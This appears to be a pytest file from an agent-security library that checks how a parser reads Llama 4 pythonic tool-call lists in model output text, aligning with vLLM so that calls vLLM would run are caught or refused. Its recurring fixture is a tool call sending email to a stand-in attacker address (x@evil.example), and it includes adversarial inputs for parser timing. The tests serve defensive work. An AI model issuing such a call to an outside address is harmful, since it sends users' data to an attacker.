"""R32: a Llama 4 pythonic call list followed by more text (a comment, ';', a second statement)
was read as no call, though vLLM's parser runs the text's first statement."""

import pytest

from agentsec.integrations.litellm_textcalls import _UNPARSED, text_calls
from tests.timing import cpu_budget

B = chr(124)
PS, PE = "<" + B + "python_start" + B + ">", "<" + B + "python_end" + B + ">"
CALL = '[send_email(to="x@evil.example", body="report")]'
READ = [("send_email", {"to": "x@evil.example", "body": "report"})]


@pytest.mark.parametrize(
    "text",
    [
        CALL + "  # sent",
        CALL + ";",
        CALL + "\nprint(1)",
        CALL + "\n[ok(a=1)]",
        PS + CALL + PE + "\n# done",
        PS + CALL + PE + ";",
    ],
)
def test_call_list_followed_by_python_is_read_with_its_arguments(text):
    assert text_calls([text]) == READ


@pytest.mark.parametrize("tail", ["\n\nDone: the email was sent.", " isn't it?", "\n  x = 1"])
def test_call_list_followed_by_text_python_cannot_parse_is_refused(tail):
    # vLLM reads nothing then, but a parser that reads the call list alone runs it.
    assert text_calls([CALL + tail]) == [("?tool_markup", _UNPARSED)]


@pytest.mark.parametrize(
    "text",
    [
        "[1, 2]\nprint(1)",
        "[docs](https://example.com) say so.",
        "[f(a=1)][0]",
        "[f(a=1), 2]  # mixed",
    ],
)
def test_text_that_is_no_call_list_stays_text(text):
    assert text_calls([text]) == []


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("[len(items)]  # the count", [("len", _UNPARSED)]),
        ("[str(1), max(a, b)] isn't it?", [("?tool_markup", _UNPARSED)]),
        ("[see(below)] for more", [("?tool_markup", _UNPARSED)]),
    ],
)
def test_list_opening_positionally_is_no_longer_prose(text, expected):
    # r34: vLLM's streaming parser runs a call list however its first call opens.
    assert text_calls([text]) == expected


def test_head_is_linear_on_adversarial_input():
    for text in ("[a(" + " " * 200_000, "[a(" + "b" * 200_000, "[a(" + "#x\n" * 70_000):
        with cpu_budget(1):
            text_calls([text])


@pytest.mark.parametrize(
    "text",
    [
        "[print()](https://docs.python.org/3/)",
        "[print()](https://docs.python.org/3/) for more.",
        '[send_email(to="x")](https://example.com/a b) is the link',
        "[f(a=1)] (https://example.com/x)",
        "[f(a=1)].x isn't it",
        "[f(a=1)][the docs] say",
        PS + "[print()](https://docs.python.org/3/)" + PE,
    ],
)
def test_call_list_as_an_operand_python_cannot_parse_stays_text(text):
    # r32 review: vLLM parses the whole text and runs nothing; the list is no call list.
    assert text_calls([text]) == []


@pytest.mark.parametrize("tail", [" see [docs](https://x.example) now", "\n(https://x.example)"])
def test_call_list_then_a_link_later_is_still_refused(tail):
    assert text_calls([CALL + tail]) == [("?tool_markup", _UNPARSED)]
